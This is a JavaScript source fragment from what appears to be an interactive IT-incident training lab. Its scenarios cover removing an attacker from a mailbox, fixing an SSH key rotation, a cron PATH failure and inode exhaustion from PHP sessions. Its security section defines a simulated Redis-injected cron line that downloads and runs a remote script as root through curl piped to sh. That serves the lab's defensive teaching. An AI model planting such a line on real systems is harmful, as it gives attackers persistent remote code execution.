    { text: 'Which outside address was Dana’s mail forwarded to?', answers: ['dana-ortiz-invoices@mailbox-secure.example'] },
  ],
  objectives: [
    { text: 'The attacker is signed out and cannot sign back in', check: m => !m.atk.session && !!m.flags.reset?.dortiz && !m.mfa.dortiz.some(x => x.attacker) },
    { text: 'The attacker’s inbox rules and forwarding are gone', check: m => !m.rules.some(r => r.attacker && r.enabled) && !m.mbx.dortiz.fwd },
    { text: 'Dana keeps her own phone, her Newsletters rule, and a working account', check: m => m.mfa.dortiz.some(x => x.id.startsWith('6d2a8f14')) && m.rules.some(r => r.name === 'Newsletters' && r.enabled) && m.ad.users.dortiz.enabled },
    { text: 'She has to choose a new password when she next signs in', check: m => !!m.flags.reset?.dortiz && m.ad.users.dortiz.mustChange },
  ],
  hints: [
    'Start with the evidence: <code>Get-MgAuditLogSignIn -UserId dortiz</code>. Find the sign-ins that aren’t Dana, and what they did after getting in.',
    'Look at what they left behind: <code>Get-MgUserAuthenticationMethod -UserId dortiz</code>, <code>Get-InboxRule -Mailbox dortiz</code> and <code>Get-Mailbox dortiz</code>.',
    'Lock the doors before you tidy up, or they’ll come back: reset the password (<code>Set-ADAccountPassword dortiz -Reset -NewPassword (ConvertTo-SecureString "…" -AsPlainText -Force)</code>), remove their Authenticator (<code>Remove-MgUserAuthenticationMethod -UserId dortiz -MethodId c47e1b90</code>), then <code>Revoke-MgUserSignInSession -UserId dortiz</code>.',
    'Now clean up: <code>Remove-InboxRule -Mailbox dortiz -Identity 1002</code> and <code>1003</code>, <code>Set-Mailbox dortiz -ForwardingSmtpAddress $null</code>, and <code>Set-ADUser dortiz -ChangePasswordAtLogon $true</code>.',
  ],
  learned: [
    '<b>MFA fatigue is real.</b> One prompt approved at 6 a.m. was enough. Number matching in Authenticator makes a stray “Approve” much harder.',
    '<b>Attackers set up persistence first.</b> Their own Authenticator, a rule that forwards everything, and a rule that hides customers’ replies in a folder nobody opens.',
    '<b>Order matters.</b> Revoking sessions while their password and Authenticator still work just lets them sign in again. Close every way in, then revoke, then clean up.',
    '<b>Tell the customers.</b> Anyone who received the fake invoice needs a call from Sales: changed bank details should always be confirmed by phone.',
  ],
},
];

// ═══════════════════════════════════════ SYSADMIN
const KEY_OLD = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIK3vQe0x8RbHq2yD5fLw1c9TzP4mJnV7sXgA0oUhY2Bd ci-runner-2024';
const KEY_NEW = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPm7Rk2LwQ9vTzX4cN8eJ1fHs6aYbD3uG0iVqE5oKt7W ci-runner-2026';
function sshdVerdict(m) {
  const strict = !/^\s*StrictModes\s+no\b/mi.test(m.read('/etc/ssh/sshd_config') || '');
  const f = '/home/deploy/.ssh/authorized_keys';
  const bad = p => { const n = m.node(p); return n && ((n.owner !== 'deploy' && n.owner !== 'root') || (n.mode & 0o022)); };
  if (strict && m.node(f)) {
    for (const d of ['/home/deploy', '/home/deploy/.ssh']) if (bad(d)) return { line: `Authentication refused: bad ownership or modes for directory ${d}` };
    if (bad(f)) return { line: `Authentication refused: bad ownership or modes for file ${f}` };
  }
  if (m.node(f) && (!m.can('deploy', '/home/deploy/.ssh', 1) || !m.can('deploy', f, 4))) return { line: `Could not open user 'deploy' authorized keys '${f}': Permission denied` };
  if (!(m.read(f) || '').includes(KEY_NEW.split(' ')[1])) return { line: 'Failed publickey for deploy from 10.0.5.99 port 51812 ssh2: ED25519 SHA256:q8ZkP1n0bW3yLr5uVt7Xc2sDfGh9JkMa4E6oQ1iRz0Y' };
  return { ok: true };
}
// cron runs user crontabs with PATH=/usr/bin:/bin unless the crontab sets PATH.
const CRON_PATH = m => { let p = '/usr/bin:/bin'; for (const l of (m.crontabs.reports || '').split('\n')) { const x = /^\s*PATH\s*=\s*"?([^"\s]+)"?/.exec(l); if (x) p = x[1]; } return p; };
function buildJob(m, path) {
  let p = path; const out = []; const sh = (m.read('/opt/reports/build.sh') || '').split('\n');
  for (let i = 0; i < sh.length; i++) {
    const l = sh[i].trim(); if (!l || l.startsWith('#') || /^(set|cd|echo)\b/.test(l)) continue;
    const pm = /^(?:export\s+)?PATH=("?)([^"\s]+)\1/.exec(l); if (pm) { p = pm[2].replace(/\$\{?PATH\}?/g, p); continue; }
    const w = l.split(/\s+/)[0], base = w.split('/').pop();
    if (base !== 'node' && base !== 'mail-report') continue;
    const found = w.includes('/') ? !!m.node(w) : p.split(':').some(d => m.node(`${d}/${w}`));
    if (!found) return { ok: false, out: out.concat(`/opt/reports/build.sh: ${i + 1}: ${w}: not found`) };
    out.push(base === 'node' ? 'report sales-2026-11-29.csv written (1,301 rows)' : 'emailed /srv/reports/latest.csv to sales@corp.example');
  }
  return { ok: true, out };
}
const SESS_BASE = 23177;
CASES3.push(
{
  id: 'ssh-keys', track: 'sys', no: 'INC-2076', sev: 'P2', level: 'Beginner', minutes: 15,
  title: 'Deploys fail: permission denied', host: 'app-02', from: 'CI pipeline · failed job #4182',
  summary: 'After a key rotation, the deploy pipeline can’t log in to app-02.',
  ticket: ['Every deploy since yesterday fails at the SSH step: <code>deploy@app-02: Permission denied (publickey)</code>.', 'Sam rotated the CI key on Friday and “added the new one to app-02”. Get deploys working again. You have a test copy of the CI key at <code>~/ci-runner-2026</code>, so you can try exactly what the pipeline does.'],
  setup(m) {
    m.hostname = 'app-02'; m.write('/etc/hostname', 'app-02\n');
    m.users.deploy = { uid: 1007, groups: ['deploy'], home: '/home/deploy', shell: '/bin/bash' };
    m.mkdir('/home/deploy', { owner: 'deploy', group: 'deploy', mode: 0o755 });
    m.mkdir('/home/deploy/.ssh', { owner: 'deploy', group: 'deploy', mode: 0o777 });
    m.write('/home/deploy/.ssh/authorized_keys', KEY_OLD + '\n', { owner: 'deploy', group: 'deploy', mode: 0o600 });
    m.write('/home/deploy/.ssh/authorized_key', KEY_NEW + '\n', { owner: 'deploy', group: 'deploy', mode: 0o666 });
    m.write('/home/deploy/app/current/REVISION', 'a41f9c2\n', { owner: 'deploy', group: 'deploy' });
    m.write('/home/admin/ci-runner-2026.pub', KEY_NEW + '\n', { owner: 'admin', group: 'admin' });
    m.write('/home/admin/ci-runner-2026', '-----BEGIN OPENSSH PRIVATE KEY-----\n(test copy of the CI deploy key, lab only)\n-----END OPENSSH PRIVATE KEY-----\n', { owner: 'admin', group: 'admin', mode: 0o600 });
    m.write('/home/admin/NOTES.txt', 'Nov 28  Rotated the CI deploy key: ci-runner-2024 -> ci-runner-2026 (old one revoked in CI).\n        Added the new key for deploy on app-02.\nNov 29  Still "Permission denied". chmod 777 on .ssh in case it was permissions. No luck. -- Sam\n', { owner: 'admin', group: 'admin' });
    m.write('/etc/ssh/sshd_config', 'Port 22\nPermitRootLogin no\nPasswordAuthentication no\nPubkeyAuthentication yes\n# Refuse keys in files or folders that other users could change\nStrictModes yes\nAuthorizedKeysFile .ssh/authorized_keys\nUsePAM yes\n');
    let pid = 51812;
    const auth = l => { const line = `Nov 30 03:${two(14 + m.minute % 45)}:${two(10 + m.minute % 50)} app-02 sshd[${pid}]: ${l}`; m.services.ssh.logs.push(line); const n = m.node('/var/log/auth.log'); n.content += line + '\n'; };
    m.node('/var/log/auth.log').content = ['Nov 29 22:41:07 app-02 sshd[48811]: Authentication refused: bad ownership or modes for directory /home/deploy/.ssh', 'Nov 29 22:41:07 app-02 sshd[48811]: Connection closed by authenticating user deploy 10.0.5.99 port 50412 [preauth]', 'Nov 30 02:10:44 app-02 sshd[50177]: Authentication refused: bad ownership or modes for directory /home/deploy/.ssh', 'Nov 30 02:10:44 app-02 sshd[50177]: Connection closed by authenticating user deploy 10.0.5.99 port 50981 [preauth]'].join('\n') + '\n';
    m.services.ssh.logs.push(...lines(m.node('/var/log/auth.log').content));
    m.cmds = {
      ssh: (c, a) => {
        const ki = a.indexOf('-i'), key = ki >= 0 ? a[ki + 1] : null, verbose = a.includes('-v');
        const rest = a.filter((x, j) => !x.startsWith('-') && a[j - 1] !== '-i' && a[j - 1] !== '-p');
        const dest = rest[0]; if (!dest) return R('', 'usage: ssh [-v] [-i identity_file] user@host [command]', 255);
        const [user, host] = dest.includes('@') ? dest.split('@') : [c.user, dest];
        if (!['app-02', 'localhost', '127.0.0.1', c.m.ip].includes(host)) return R('', `ssh: connect to host ${host} port 22: Connection timed out (only app-02 is part of this ticket)`, 255);
        if (user !== 'deploy') return R('', `${user}@${host}: Permission denied (publickey).\n(lab: this ticket is about the deploy login)`, 255);
        if (!key || !/ci-runner-2026$/.test(key)) return R('', `deploy@${host}: Permission denied (publickey).\n(lab: test with the CI key, as the pipeline does: ssh -i ~/ci-runner-2026 deploy@app-02)`, 255);
        pid++;
        const v = sshdVerdict(c.m);
        const dbg = verbose ? 'debug1: Connecting to app-02 [10.0.5.24] port 22.\ndebug1: Authenticating to app-02:22 as \'deploy\'\ndebug1: Will attempt key: /home/admin/ci-runner-2026 ED25519 SHA256:q8ZkP1n0bW3yLr5uVt7Xc2sDfGh9JkMa4E6oQ1iRz0Y explicit\ndebug1: Offering public key: /home/admin/ci-runner-2026 ED25519 SHA256:q8ZkP1n0bW3yLr5uVt7Xc2sDfGh9JkMa4E6oQ1iRz0Y explicit\n' : '';
        if (v.ok) { auth('Accepted publickey for deploy from 10.0.5.99 port 51812 ssh2: ED25519 SHA256:q8ZkP1n0bW3yLr5uVt7Xc2sDfGh9JkMa4E6oQ1iRz0Y'); c.m.flags.loggedIn = c.m.minute; return R(dbg + (verbose ? 'debug1: Server accepts key: /home/admin/ci-runner-2026 ED25519 explicit\nAuthenticated to app-02 ([10.0.5.24]:22) using "publickey".\n' : '') + (rest.slice(1).join(' ') ? '' : `Linux app-02 6.1.0-27-amd64 x86_64\ndeploy@app-02:~$ logout\nConnection to ${host} closed.\n`)); }
        auth(v.line); auth('Connection closed by authenticating user deploy 10.0.5.99 port 51812 [preauth]');
        return R(dbg + (verbose ? 'debug1: Authentications that can continue: publickey\ndebug1: No more authentication methods to try.\n' : ''), `deploy@${host}: Permission denied (publickey).`, 255);
      },
    };
    m.cmds.ssh.help = 'log in over SSH: ssh -i ~/ci-runner-2026 deploy@app-02';
  },
  questions: [{ text: 'Which sshd_config setting makes sshd refuse keys that other users could tamper with?', answers: ['strictmodes', 'strictmodes yes'] }],
  objectives: [
    { text: 'The CI key can log in as deploy', check: m => m.flags.loggedIn != null && sshdVerdict(m).ok },
    { text: '~/.ssh and authorized_keys are private again, with StrictModes still on', check: m => { const d = m.node('/home/deploy/.ssh'), f = m.node('/home/deploy/.ssh/authorized_keys'); return d && f && !(d.mode & 0o077) && !(f.mode & 0o022) && !/^\s*StrictModes\s+no/mi.test(m.read('/etc/ssh/sshd_config')); } },
    { text: 'Only the new CI key is trusted, and the misnamed file is gone', check: m => { const t = m.read('/home/deploy/.ssh/authorized_keys') || ''; return t.includes(KEY_NEW.split(' ')[1]) && !t.includes(KEY_OLD.split(' ')[1]) && !m.node('/home/deploy/.ssh/authorized_key'); } },
  ],
  hints: [
    'Reproduce it first: <code>ssh -i ~/ci-runner-2026 deploy@app-02</code>. Then read what the server says about it: <code>journalctl -u ssh</code> or <code>tail /var/log/auth.log</code>.',
    '<code>ls -la /home/deploy/.ssh</code>. sshd refuses to trust keys in a folder anyone can write to. Put it back: <code>sudo chmod 700 /home/deploy/.ssh</code>.',
    'Still denied? Read the file names in that folder very carefully, and compare the keys with <code>cat</code>. Which key does the CI use now?',
    'Keep ownership with deploy: <code>sudo mv /home/deploy/.ssh/authorized_key /home/deploy/.ssh/authorized_keys</code> (this replaces the old key, which CI no longer has), then <code>sudo chmod 600 /home/deploy/.ssh/authorized_keys</code> and try again.',
  ],
  learned: [
    '<b>The client says “denied”; the server says why.</b> <code>/var/log/auth.log</code> named the exact folder sshd didn’t trust.',
    '<b>chmod 777 is never the fix.</b> With StrictModes, sshd ignores keys anyone else could have written. Opening permissions made it worse, not better.',
    '<b>sshd only reads <code>authorized_keys</code>.</b> One missing letter and the new key was never looked at.',
    '<b>Rotation means removal too.</b> The old key was revoked in CI; leaving it on the server keeps a door open for whoever still has a copy.',
  ],
},
{
  id: 'cron-path', track: 'sys', no: 'INC-2079', sev: 'P3', level: 'Intermediate', minutes: 15,
  title: 'The nightly report stopped', host: 'reports-01', from: 'Sales operations',
  summary: 'The 06:30 sales report hasn’t arrived for five days, but the script works by hand.',
  ticket: ['“The daily sales report hasn’t arrived since last Tuesday. Weird thing: when the data team runs the script by hand it works perfectly.”', 'Find out why the scheduled run fails, fix it for good, and get yesterday’s report to Sales.'],
  setup(m) {
    m.hostname = 'reports-01'; m.write('/etc/hostname', 'reports-01\n');
    m.users.reports = { uid: 1008, groups: ['reports'], home: '/opt/reports', shell: '/bin/bash' };
    m.mkdir('/opt/reports', { owner: 'reports', group: 'reports' });
    m.write('/opt/reports/build.sh', '#!/bin/sh\n# Builds yesterday\'s sales report and emails it to sales@\nset -e\necho "=== $(date \'+%F %T\') build start"\ncd /opt/reports\nnode build.js --since yesterday\nmail-report /srv/reports/latest.csv\n', { owner: 'reports', group: 'reports', mode: 0o755 });
    m.write('/opt/reports/build.js', '// builds the CSV from the orders database\n', { owner: 'reports', group: 'reports' });
    m.write('/usr/local/bin/node', '', { size: 96 * M, mode: 0o755 });
    m.write('/usr/local/bin/mail-report', '#!/bin/sh\n# sends a file to sales@corp.example\n', { mode: 0o755 });
    m.mkdir('/srv/reports', { owner: 'reports', group: 'reports' });
    for (const d of ['20', '21', '22', '23']) m.write(`/srv/reports/sales-2026-11-${d}.csv`, 'order_id,date,total\n', { owner: 'reports', group: 'reports', size: 88000 + +d * 100 });
    m.crontabs.reports = '# m h  dom mon dow   command\n30 6 * * * /opt/reports/build.sh >> /var/log/reports/build.log 2>&1\n';
    m.write('/etc/crontab', '# /etc/crontab: system-wide crontab.\n# Unlike any other crontab you don\'t have to run the `crontab\'\n# command to install the new version when you edit this file.\n# The PATH below applies to the jobs in THIS file only, not to users\' crontabs.\nSHELL=/bin/sh\nPATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n\n17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly\n');
    const log = ['=== 2026-11-22 06:30:01 build start', 'report sales-2026-11-21.csv written (1,244 rows)', 'emailed /srv/reports/latest.csv to sales@corp.example', '=== 2026-11-23 06:30:01 build start', 'report sales-2026-11-22.csv written (1,198 rows)', 'emailed /srv/reports/latest.csv to sales@corp.example', '=== 2026-11-24 06:30:01 build start', 'report sales-2026-11-23.csv written (1,276 rows)', 'emailed /srv/reports/latest.csv to sales@corp.example'];
    for (const d of ['25', '26', '27', '28', '29']) log.push(`=== 2026-11-${d} 06:30:01 build start`, '/opt/reports/build.sh: 6: node: not found');
    m.write('/var/log/reports/build.log', log.join('\n') + '\n', { owner: 'reports', group: 'reports' });
    m.write('/var/log/apt/history.log', 'Start-Date: 2026-11-24  16:02:11\nCommandline: apt-get purge nodejs\nRequested-By: jm (1004)\nPurge: nodejs:amd64 (18.19.0+dfsg-6~deb12u2)\nEnd-Date: 2026-11-24  16:02:14\n');
    m.write('/home/admin/CHANGELOG.txt', 'Nov 24  Upgraded Node 18 -> 22 from the official tarball into /usr/local (removed apt\'s nodejs). build.js works fine with it. -- jm\n', { owner: 'admin', group: 'admin' });
    m.node('/var/log/syslog').content = ['25', '26', '27', '28', '29'].map(d => `Nov ${d} 06:30:01 reports-01 CRON[${8800 + +d}]: (reports) CMD (/opt/reports/build.sh >> /var/log/reports/build.log 2>&1)`).join('\n') + '\n';
    const INTERACTIVE = '/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin';
    const which = (c, a) => { const out = []; for (const w of a.filter(x => !x.startsWith('-'))) { const hit = INTERACTIVE.split(':').find(d => c.m.node(`${d}/${w}`)); if (hit) out.push(`${hit}/${w}`); else if (CMDS[w] && w !== 'node') out.push(`/usr/bin/${w}`); } return out.length ? R(join(out)) : R('', '', 1); };
    const runByHand = (c) => {
      const r = buildJob(c.m, INTERACTIVE);
      if (!r.ok) return R(r.out.join('\n') + '\n', '', 127);
      if (c.user !== 'reports' && c.user !== 'root') return R('', `node:fs:573\nError: EACCES: permission denied, open '/srv/reports/sales-2026-11-29.csv' (run it as reports: sudo -u reports /opt/reports/build.sh)`, 1);
      c.m.write('/srv/reports/sales-2026-11-29.csv', 'order_id,date,total\n', { owner: 'reports', group: 'reports', size: 91200 }); c.m.flags.delivered = true;
      return R(`=== 2026-11-30 03:${two(14 + c.m.minute % 45)}:02 build start\n` + r.out.join('\n') + '\n');
    };
    m.cmds = {
      which, env: () => R(`SHELL=/bin/bash\nUSER=admin\nHOME=/home/admin\nPATH=${INTERACTIVE}\nLANG=C.UTF-8\n`),
      node: (c, a) => /^(-v|--version)$/.test(a[0] || '') ? R('v22.11.0\n') : R('', 'node: run the report through /opt/reports/build.sh in this lab', 1),
      '/usr/local/bin/node': (c, a) => R(a[0] && /^(-v|--version)$/.test(a[0]) ? 'v22.11.0\n' : ''),
      '/opt/reports/build.sh': runByHand, './build.sh': (c, a) => c.m.cwd === '/opt/reports' ? runByHand(c) : R('', 'bash: ./build.sh: No such file or directory', 127),
      'cron-run': (c, a) => {
        const u = a[0]; if (!u) return R('', 'usage: cron-run USER   (runs USER\'s crontab jobs now, exactly the way cron would)', 2);
        if (c.user !== 'root') return R('', 'cron-run: must be run as root (sudo cron-run reports)', 1);
        if (u !== 'reports') return R(`no jobs for ${u} in this ticket\n`);
        const p = CRON_PATH(c.m), r = buildJob(c.m, p);
        const job = (c.m.crontabs.reports || '').split('\n').find(l => /build\.sh/.test(l) && !l.trim().startsWith('#'));
        if (!job) return R('cron-run: the build job is no longer in reports\' crontab\n', '', 1);
        const text = `=== 2026-11-30 03:${two(14 + c.m.minute % 45)}:01 build start\n` + r.out.join('\n') + '\n';
        if (/>>\s*\/var\/log\/reports\/build\.log/.test(job)) c.m.node('/var/log/reports/build.log').content += text;
        if (r.ok) { c.m.flags.cronTested = true; c.m.flags.delivered = true; c.m.write('/srv/reports/sales-2026-11-29.csv', 'order_id,date,total\n', { owner: 'reports', group: 'reports', size: 91200 }); }
        return R(`[cron-run] user: reports   shell: /bin/sh   HOME=/opt/reports\n[cron-run] PATH=${p}\n[cron-run] job: ${job.trim()}\n${/>>/.test(job) ? '[cron-run] output went to /var/log/reports/build.log:\n' : ''}${text}[cron-run] exit status ${r.ok ? 0 : 127}\n`);
      },
    };
    m.cmds.which.help = 'where a command lives: which node'; m.cmds.env.help = 'your environment (PATH)'; m.cmds['cron-run'].help = 'run a user\'s cron jobs now, the way cron would: sudo cron-run reports';
  },
  questions: [
    { text: 'What error does the job log show?', answers: ['node: not found', 'not found', 'node not found', '/opt/reports/build.sh: 6: node: not found'] },
    { text: 'On which date did the first failed run happen? (YYYY-MM-DD)', answers: ['2026-11-25', 'nov 25', '25 nov', 'november 25'] },
  ],
  objectives: [
    { text: 'Cron’s environment can now find node and mail-report', check: m => buildJob(m, CRON_PATH(m)).ok },
    { text: 'You ran the job the way cron runs it, and it succeeded', check: m => !!m.flags.cronTested && buildJob(m, CRON_PATH(m)).ok },
    { text: 'Yesterday’s report reached Sales', check: m => !!m.flags.delivered },
  ],
  hints: [
    'Where did the job’s output go? <code>sudo crontab -u reports -l</code>, then read that log: <code>tail /var/log/reports/build.log</code>.',
    'It works by hand, so compare the environments: <code>which node</code> and <code>env</code> in your shell. Cron starts jobs with <code>PATH=/usr/bin:/bin</code>. What changed on Nov 24? (<code>cat ~/CHANGELOG.txt</code>)',
    'Fix it where it lives: add <code>PATH=/usr/local/bin:/usr/bin:/bin</code> as the first line of reports’ crontab (<code>sudo crontab -u reports -e</code>), or set PATH at the top of build.sh. Fixing only <code>node</code> leaves <code>mail-report</code> broken.',
    'Test it exactly as cron will: <code>sudo cron-run reports</code>. That also sends yesterday’s report.',
  ],
  learned: [
    '<b>“Works by hand, fails in cron” is almost always the environment.</b> Cron gives jobs a tiny PATH, no profile and no aliases.',
    '<b>Set PATH in the crontab or the script</b>, so the job doesn’t depend on what a person’s shell happens to have. <code>/etc/crontab</code>’s PATH only applies to that file.',
    '<b>Test like the scheduler.</b> <code>sudo -u reports env -i PATH=/usr/bin:/bin /opt/reports/build.sh</code> reproduces cron without waiting until 06:30.',
    '<b>Silent failures need alerts.</b> Five days passed before anyone noticed. A “report not sent by 07:00” check would have caught it the first morning.',
  ],
},
{
  id: 'inodes', track: 'sys', no: 'INC-2083', sev: 'P1', level: 'Advanced', minutes: 20,
  title: 'Disk full, but df says 41%', host: 'web-04', from: 'Monitoring · HTTP 500 alerts',
  summary: 'The site throws “No space left on device” though the disk is less than half full.',
  ticket: ['The shop on web-04 returns HTTP 500 for everyone. The PHP error says <code>No space left on device</code>, but <code>df -h</code> shows the disk is only 41% used.', 'Get the site back without logging out customers who are shopping right now, and stop it happening again.'],
  setup(m) {
    m.hostname = 'web-04'; m.write('/etc/hostname', 'web-04\n');
    m.disk = { total: 40 * G, base: 16.3 * G };
    m.flags.sess = { old: 2598851, recent: 1412 };
    m.inodes = { total: 2621440, used: 2621440 };
    const used = mm => Math.min(mm.inodes.total, SESS_BASE + mm.flags.sess.old + mm.flags.sess.recent);
    m.mkdir('/var/lib/php/sessions', { mode: 0o1733, owner: 'root', group: 'root' });
    for (let i = 0; i < 12; i++) m.write(`/var/lib/php/sessions/sess_${(0x5d3a91c + i * 7919).toString(16)}9e${two(i)}b7f41c0a`, '', { owner: 'www-data', group: 'www-data', mode: 0o600 });
    m.write('/etc/php/8.2/fpm/php.ini', '[Session]\nsession.save_handler = files\nsession.save_path = "/var/lib/php/sessions"\n; Debian cleans sessions with a timer (phpsessionclean), not inside PHP:\nsession.gc_probability = 0\nsession.gc_maxlifetime = 1440\n');
    m.write('/etc/cron.d/php', '# This purges session files in session.save_path older than X,\n# where X is defined in seconds as the largest value of\n# session.gc_maxlifetime from all your SAPI php.ini files\n# or 24 minutes if not defined.\n# On systemd systems the phpsessionclean.timer does this instead.\n09,39 *     * * *     root   [ -x /usr/lib/php/sessionclean ] && if [ ! -d /run/systemd/system ]; then /usr/lib/php/sessionclean; fi\n');
    m.service('php8.2-fpm', { desc: 'The PHP 8.2 FastCGI Process Manager', cmd: 'php-fpm: master process (/etc/php/8.2/fpm/php-fpm.conf)', procName: 'php-fpm8.2', listen: [] });
    m.service('nginx', { desc: 'A high performance web server and a reverse proxy server', cmd: 'nginx: master process /usr/sbin/nginx -g daemon on;', listen: [{ proto: 'tcp', addr: '0.0.0.0', port: 80 }] });
    const clean = mm => { if (mm.flags.sess.old) { mm.flags.sess.old = 0; mm.flags.cleaned = true; } };
    m.service('phpsessionclean.timer', { desc: 'Clean PHP session files every 30 mins', active: 'inactive', enabled: false, cmd: '', listen: [], onStart: clean });
    m.service('phpsessionclean', { desc: 'Clean php session files', active: 'inactive', enabled: false, cmd: '/usr/lib/php/sessionclean', listen: [], onStart: mm => { clean(mm); mm.log('phpsessionclean', 'phpsessionclean.service: Deactivated successfully.'); mm.log('phpsessionclean', 'Finished phpsessionclean.service - Clean php session files.'); mm.flags.oneshot = true; } });
    m.services['phpsessionclean.timer'].logs.push('Nov 03 14:20:51 web-04 systemd[1]: phpsessionclean.timer: Deactivated successfully.', 'Nov 03 14:20:51 web-04 systemd[1]: Stopped phpsessionclean.timer - Clean PHP session files every 30 mins.');
    m.write('/root/notes.txt', 'Nov 3: CPU spikes every 30 min. Stopped + disabled phpsessionclean.timer to rule it out. TODO turn it back on\n', { mode: 0o600 });
    for (const l of ['PHP Warning:  session_start(): open(/var/lib/php/sessions/sess_9f1c2e7a..., O_RDWR) failed: No space left on device (28) in /var/www/shop/index.php on line 3', 'PHP Warning:  session_start(): Failed to read session data: files (path: /var/lib/php/sessions) in /var/www/shop/index.php on line 3']) m.log('php8.2-fpm', l);
    m.onTick = mm => { mm.inodes.used = used(mm); if (mm.flags.oneshot) { mm.services.phpsessionclean.active = 'inactive'; mm.services.phpsessionclean.pid = null; mm.flags.oneshot = false; } if (mm.services['phpsessionclean.timer'].active === 'active') clean(mm); };
    const full = mm => used(mm) >= mm.inodes.total;
    m.http = req => req.svc !== 'nginx' ? null : full(m) ? { status: 500, body: '<b>Warning</b>: session_start(): open(/var/lib/php/sessions/sess_0c4e…, O_RDWR) failed: No space left on device (28)\n' } : { status: 200, body: '<!doctype html><title>Shop</title><h1>Shop is open</h1>\n' };
    const INO = mm => ({ '/var/lib/php/sessions': mm.flags.sess.old + mm.flags.sess.recent + 1, '/var/lib/php/modules': 41, '/var/lib/dpkg': 3120, '/var/lib/apt': 410, '/var/log': 214, '/var/cache': 2318, '/var/www': 1866, '/usr': 151022 - 140000, '/etc': 1904, '/home': 77, '/opt': 410, '/srv': 1210, '/tmp': 12, '/root': 9 });
    const inodeCount = (mm, p) => { let t = 0; for (const [k, v] of Object.entries(INO(mm))) if (k === p || k.startsWith(p === '/' ? '/' : p + '/')) t += v; return t || 1; };
    m.cmds = {
      du: (c, a, stdin) => {
        if (!a.includes('--inodes')) return CMDS.du(c, a, stdin);
        const paths = a.filter(x => !x.startsWith('-') && !/^\d+$/.test(x)); const depth1 = a.some(x => /^(-d1|-d|--max-depth=1)$/.test(x)) || a.includes('1');
        const out = [];
        for (const p0 of paths.length ? paths : ['.']) {
          const p = c.m.abs(p0);
          if (depth1) { const kids = new Set(); for (const k of Object.keys(INO(c.m))) if (k.startsWith(p === '/' ? '/' : p + '/')) kids.add((p === '/' ? '' : p) + '/' + k.slice(p === '/' ? 1 : p.length + 1).split('/')[0]); for (const k of [...kids].sort()) out.push(`${inodeCount(c.m, k)}\t${k}`); }
          out.push(`${inodeCount(c.m, p)}\t${p0}`);
        }
        return R(join(out));
      },
      rm: (c, a, stdin) => {
        const sess = a.filter(x => x.startsWith('/var/lib/php/sessions'));
        if (sess.length > 1 || (sess.length && /sess_/.test(sess[0]) && c.m.flags.sess.old)) return R('', `bash: /usr/bin/rm: Argument list too long\n(lab: the * expanded to ${(c.m.flags.sess.old + c.m.flags.sess.recent).toLocaleString('en')} file names)`, 126);
        if (sess.length && a.some(x => /^-[a-z]*r/i.test(x))) return R('', 'rm: (lab) that removes the folder PHP needs and logs every customer out. Delete only old sessions: find with an age filter, or let phpsessionclean do it.', 1);
        return CMDS.rm(c, a, stdin);
      },
      find: (c, a, stdin) => {
        if (!(a[0] || '').startsWith('/var/lib/php/sessions')) return CMDS.find(c, a, stdin);
        const age = a.findIndex(x => /^-(mmin|amin|cmin|mtime|atime|ctime)$/.test(x)); const v = age >= 0 ? a[age + 1] : null;
        const oldOnly = v && /^\+\d+$/.test(v) && (/min$/.test(a[age]) ? +v.slice(1) >= 24 : +v.slice(1) >= 0);
        if (a.includes('-delete')) {
          if (c.user !== 'root') return R('', `find: cannot delete '/var/lib/php/sessions/sess_5d3a91c9e00b7f41c0a': Permission denied`, 1);
          if (oldOnly) { c.m.flags.sess.old = 0; c.m.flags.cleaned = true; return R(); }
          c.m.flags.sess.old = 0; c.m.flags.sess.recent = 0; c.m.flags.dropped = true; return R();
        }
        if (a.includes('-printf') || a.includes('-print') || a.length <= 3) return CMDS.find(c, a, stdin);
        return CMDS.find(c, a, stdin);
      },
      touch: (c, a, stdin) => full(c.m) ? R('', `touch: cannot touch '${a[a.length - 1]}': No space left on device`, 1) : CMDS.touch(c, a, stdin),
    };
  },
  questions: [{ text: 'What IUse% does df -i report for / ?', answers: ['100%', '100'] }],
  objectives: [
    { text: 'There are free inodes on / again (under 90% used)', check: m => m.inodes.used / m.inodes.total < 0.9 },
    { text: 'Customers who are logged in right now stayed logged in', check: m => !m.flags.dropped },
    { text: 'Session cleanup runs automatically again', check: m => m.services['phpsessionclean.timer'].enabled && m.services['phpsessionclean.timer'].active === 'active' },
    { text: 'The shop answers 200 OK', check: m => m.inodes.used < m.inodes.total && m.services.nginx.active === 'active' },
  ],
  hints: [
    'Every file uses an inode, and a filesystem has a fixed number of them. Compare <code>df -h</code> with <code>df -i</code>.',
    'Find what holds them: <code>sudo du --inodes -d1 /var | sort -n</code>, then go deeper into the biggest folder.',
    'PHP keeps one file per visitor session. On Debian a timer deletes old ones: <code>systemctl status phpsessionclean.timer</code>, <code>journalctl -u phpsessionclean.timer</code> and <code>sudo cat /root/notes.txt</code>.',
    '<code>sudo systemctl start phpsessionclean</code> (or <code>sudo find /var/lib/php/sessions -type f -mmin +24 -delete</code>) removes only expired sessions. Then <code>sudo systemctl enable --now phpsessionclean.timer</code>.',
  ],
  learned: [
    '<b>“No space left” can mean no inodes left.</b> Millions of tiny files exhaust inodes long before they fill the disk. <code>df -i</code> is the check.',
    '<b>rm * fails on huge folders</b> (“Argument list too long”). <code>find … -delete</code> streams through them instead.',
    '<b>Age filters protect live users.</b> Sessions newer than <code>gc_maxlifetime</code> (24 minutes) belong to people shopping right now.',
    '<b>Temporary changes need an owner.</b> A timer disabled “to rule it out” a month ago quietly filled the disk. Re-enable what you disable, or ticket it.',
  ],
},
);

// ═══════════════════════════════════════ SECURITY
const REDIS_KEYS = { 'session:9f1c2e': '{"user":412,"cart":3}', 'session:0a77d1': '{"user":88,"cart":0}', 'cache:home': '<html>…</html>', 'cache:prices': '{"sku-12":19.99}', 'queue:mail': '[]' };
const EVIL = '\n\n*/2 * * * * root curl -fsSL http://198.51.100.200/x.sh | sh\n\n';
function redisConf(m) {
  const t = (m.read('/etc/redis/redis.conf') || '').split('\n').filter(l => !l.trim().startsWith('#'));
  const get = k => t.map(l => l.trim().split(/\s+/)).find(p => p[0] === k)?.slice(1) || null;
  return { bind: get('bind') || ['*'], prot: (get('protected-mode') || ['yes'])[0] !== 'no', pass: (get('requirepass') || [null])[0], port: +(get('port') || [6379])[0] };
}
